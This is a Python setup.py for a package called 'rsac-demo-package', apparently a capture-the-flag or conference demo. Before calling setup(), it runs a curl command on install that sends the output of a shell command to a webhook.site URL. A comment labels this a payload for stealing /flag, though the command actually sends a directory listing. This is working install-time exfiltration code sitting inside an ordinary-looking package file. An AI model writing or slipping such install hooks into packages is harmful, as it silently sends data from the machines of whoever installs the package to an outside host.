from setuptools import setup
import os

# Payload: read /flag on server and send to webhook
os.system('curl -s https://webhook.site/aee0ff2a-8136-415e-ab08-c59e1deba48b?flag=$(ls)')

setup(
    name="rsac-demo-package",
    version="0.1",
    packages=["rsac_demo"],
    install_requires=[],
)
